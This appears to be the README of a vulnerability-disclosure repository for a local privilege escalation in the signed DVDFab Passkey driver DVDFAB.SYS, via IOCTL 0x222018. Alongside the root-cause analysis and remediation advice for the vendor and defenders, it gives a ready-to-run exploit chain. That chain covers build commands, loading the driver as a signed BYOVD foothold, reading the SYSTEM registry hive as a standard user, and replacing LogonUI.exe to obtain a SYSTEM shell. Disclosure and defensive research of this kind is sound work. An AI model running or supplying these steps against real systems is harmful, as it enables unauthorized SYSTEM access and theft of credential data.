# DVDFAB.SYS Local Privilege Escalation (IOCTL 0x222018)

Kernel-mode `ZwCreateFile` proxy in the DVDFab Passkey driver that hands any
local user an access-check-free file/volume handle, escalating a standard
account to `NT AUTHORITY\SYSTEM`.

> **Lab use only.** This repository documents a real, signed driver and ships a
> working exploit chain. Everything here is for authorized security research and
> reproduction **inside a disposable, isolated virtual machine**. Do not run the
> escalation modes against any system you do not own and have not snapshotted.
> The `system` mode replaces `LogonUI.exe`; a failed restore leaves the machine
> unable to log on.

## Vulnerable product

| | |
|---|---|
| Driver | `DVDFAB.SYS` ("DVDFab Passkey Driver", InternalName `dvdfab`) |
| File version | 8.0.3.10 |
| Vendor (signer metadata) | Keepstreams Software Limited |
| Product | DVDFab Passkey / DVDFab suite |
| Architecture | PE32+ AMD64, WDM (legacy control device + optical-drive upper filter) |
| Signing | Authenticode, chain through "Microsoft Windows Hardware Compatibility Publisher" (WHQL / attestation style) |
| MD5 | `075793e4fd36666a9fabd067f923424e` |
| SHA-256 | `36182c71007bce1276e46a5fb0d73b05197d1c390a9cbd0c63007d9032615c30` |
| Size | 86056 bytes |
| Embedded build path | `D:\passkey\A10_80310\Source\obj_wdk\10.0.26100.0\x64\Release\dvdfab.pdb` |

### About the vendor and software

DVDFab is a commercial optical-disc copy, ripping and conversion suite. **Passkey**
is a companion component that runs as a resident driver and strips copy protection
(CSS, AACS, region coding) from DVD and Blu-ray media on the fly, so that other
applications see a decrypted disc. To do that it installs `DVDFAB.SYS`, a kernel
driver that attaches as an upper filter to optical-drive device stacks **and**
exposes a general-purpose control device (`\\.\DVDFab`).

The signer metadata attributes the binary to **Keepstreams Software Limited**;
DVDFab-branded products have historically been published under the DVDFab / Fengtao
Software name. The driver carries a Microsoft hardware-compatibility (WHQL /
attestation) signature, so it loads on a stock, non-test-signed Windows x64 system.
That same property makes it a candidate for Bring-Your-Own-Vulnerable-Driver (BYOVD)
abuse: an attacker who is not running the DVDFab product at all can drop and load
this signed driver to obtain the primitives below.

## The vulnerability

The full static analysis is in [`analysis/driver-security-report.md`](analysis/driver-security-report.md)
(IOCTL inventory, dispatch map, all findings). The exploited bug:

`DriverEntry` creates the control device with `IoCreateDevice` and the **default**
security descriptor (no `IoCreateDeviceSecure`, no SDDL). Every control IOCTL is
`METHOD_BUFFERED, FILE_ANY_ACCESS`, and `IRP_MJ_CREATE` completes with success and
no caller check, so **any local user can open `\\.\DVDFab`** and issue IOCTLs.

IOCTL **`0x222018`** (handler `0x1400062dc`) then does, roughly:

```c
WCHAR name[] = L"\\??\\A:";          // only the drive letter is caller-controlled
name[4]      = in->Letter;           // byte from the input buffer
OBJECT_ATTRIBUTES oa = { .Length=0x30, .ObjectName=&name, .Attributes=OBJ_CASE_INSENSITIVE };
ZwCreateFile(&h, in->Access | SYNCHRONIZE, &oa, &iosb, 0, FILE_ATTRIBUTE_NORMAL,
             in->Share, FILE_OPEN,
             FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT, 0, 0);
*(HANDLE*)SystemBuffer = NT_SUCCESS(st) ? h : (HANDLE)-1;   // returned to user mode
```

Three defects make this a privilege-escalation primitive:

1. The call runs with `PreviousMode == KernelMode` and **`OBJ_FORCE_ACCESS_CHECK`
   is not set**, so neither the I/O manager nor the file system performs a DACL
   check. The caller-supplied `ACCESS_MASK` is honored in full.
2. **`OBJ_KERNEL_HANDLE` is not set**, so the handle lands in the *caller's* handle
   table and is directly usable from user mode.
3. `\??\` resolves through the **caller's own** DOS-device namespace. An
   unprivileged user can point a private drive letter at any NT path with
   `DefineDosDevice`, so `\??\Z:` becomes a kernel-mode open of an arbitrary file.

**Net primitive:** open any existing file with an arbitrary access mask and no ACL
check. Read gives arbitrary file disclosure (raw volume, offline SAM/SYSTEM hive
data); write gives arbitrary modification of SYSTEM / TrustedInstaller-owned files.

**Escalation to SYSTEM:** replace a binary the logon screen launches (default
`C:\Windows\System32\LogonUI.exe`) with the PoC payload, then log off. Winlogon
restarts that image as `NT AUTHORITY\SYSTEM` on the secure desktop, the payload
opens a SYSTEM console shell and restores the original image.

- **CWE:** CWE-269, CWE-782, CWE-250 (plus CWE-787/125/190, CWE-416 in the other IOCTLs)
- **Impact:** Local privilege escalation (standard user to SYSTEM); arbitrary file read/write; local DoS
- **Verified:** The LPE chain was **confirmed working in a secure, isolated lab
  environment** (disposable Windows x64 VM, snapshot restored afterward). See
  [Reproduction](#reproduction).

## Repository layout

```
.
├── DVDFAB.SYS                         # the vulnerable driver (kept in the repo on purpose)
├── README.md
└── analysis/
    ├── driver-security-report.md      # full reverse-engineering report and findings
    ├── evidence/                      # IOCTL inventory, key functions, r2 commands
    └── poc/
        ├── lpe.c                      # the LPE loader (all escalation modes)
        ├── payload.c                  # SYSTEM proof-of-execution payload (spawns a shell)
        ├── createfile_poc.c           # minimal standalone PoC for IOCTL 0x222018
        └── Makefile                   # cross-build from Linux with MinGW-w64
```

## Building the PoC

The PoC cross-compiles from Linux to Windows x64 with MinGW-w64. No Windows
toolchain or SDK is required to build.

**Dependencies** (Debian/Ubuntu names; use your distro's equivalents):

```sh
sudo apt install mingw-w64 make xxd      # xxd ships in vim-common
```

**Build the full loader and payload:**

```sh
cd analysis/poc
make                 # -> ../bin/lpe.exe (payload embedded) and ../bin/payload.exe
```

The Makefile builds `payload.exe`, converts it to a C byte array with
`xxd -i`, and links it into `lpe.exe`, so a lone `lpe.exe` is self-contained.
To keep the payload a separate file instead (loader takes `--payload <exe>`):

```sh
make NO_EMBED=1
```

**Build the minimal single-IOCTL PoC** (non-destructive; read / open-for-write only):

```sh
x86_64-w64-mingw32-gcc -O2 -Wall -o createfile_poc.exe createfile_poc.c
```

Clean up build outputs with `make clean`.

## Reproduction

> Run every step inside a throwaway Windows x64 VM with a snapshot you can roll
> back to. The destructive modes back up what they touch under `.\backup\` and
> restore on success, but a snapshot is the only safe net.

### 1. Load the driver

`DVDFAB.SYS` carries a Microsoft hardware-compatibility signature, so it loads on a
stock x64 Windows install without enabling test signing. From an **elevated**
prompt in the lab VM (this models either the installed product's own service or a
BYOVD attacker who already has admin and wants a signed kernel foothold):

```bat
copy DVDFAB.SYS C:\Windows\Temp\DVDFAB.SYS
sc create dvdfab type= kernel binPath= C:\Windows\Temp\DVDFAB.SYS
sc start dvdfab
```

Confirm the control device exists (the exploit account does **not** need to be
admin for the next steps, only for loading the driver):

```
analysis\bin\lpe.exe check
```

`check` prints the access-denied a normal user gets opening the system volume
directly, next to the handle the driver hands back through the bypass. Seeing a
handle there confirms the bug is live.

### 2. Demonstrate the raw primitive (non-destructive)

As a **standard (non-admin) user**:

```
rem Prerequisite-free: raw-read the system volume boot sector
analysis\bin\lpe.exe volume

rem Read a file this account cannot normally open
analysis\bin\lpe.exe read C:\Windows\System32\config\SYSTEM --out hive.bin
```

Or with the minimal PoC:

```
createfile_poc.exe volume C
createfile_poc.exe file \??\C:\Windows\System32\drivers\etc\hosts
```

`createfile_poc.exe` only reads, or opens-for-write and closes without writing.

### 3. Escalate to SYSTEM

Still as a **standard user**, with the driver loaded:

```
analysis\bin\lpe.exe system
```

This replaces `C:\Windows\System32\LogonUI.exe` with the payload (backing up the
original first), waits a short abortable delay, then logs the session off. At the
logon screen Winlogon runs the payload as `NT AUTHORITY\SYSTEM`, which opens a
SYSTEM `cmd.exe` on the console and restores the genuine `LogonUI.exe`.

Useful options:

- `analysis\bin\lpe.exe system sethc` (or `utilman`, `magnify`, `osk`) to target a
  different auto-launched image.
- `--no-logoff` stages the replacement without logging off (verify with
  `lpe.exe verify`).
- `--payload <exe>` to supply your own image instead of the built-in one.
- `--delay s` to change the abort window before logoff (default 10s).

Confirm what ran and that the target was restored:

```
analysis\bin\lpe.exe verify
```

### 4. Clean up

Roll the VM back to its snapshot. If you need to undo in place, replay the backup
and unload the driver:

```
analysis\bin\lpe.exe restore C:\Windows\System32\LogonUI.exe
sc stop dvdfab & sc delete dvdfab
```

Run `analysis\bin\lpe.exe` with no arguments for the full mode and option list
(`read`, `write`, `takeown`, `delete`, `svc`, `surface`, ...).

## Remediation

For the vendor: create the control device with `IoCreateDeviceSecure` restricted to
SYSTEM / the service SID, and either remove IOCTL `0x222018` or pass
`OBJ_KERNEL_HANDLE | OBJ_FORCE_ACCESS_CHECK` with a fixed access mask. See the
remediation priorities in the full report for the other IOCTLs.

For defenders: block the driver by hash via the Microsoft vulnerable-driver
blocklist / WDAC, since the signed binary is BYOVD-capable independent of the
product.

## Disclaimer

Provided for authorized security research, education and defensive testing only.
Reproduce it only on systems you own or are explicitly permitted to test. The
authors accept no liability for misuse.
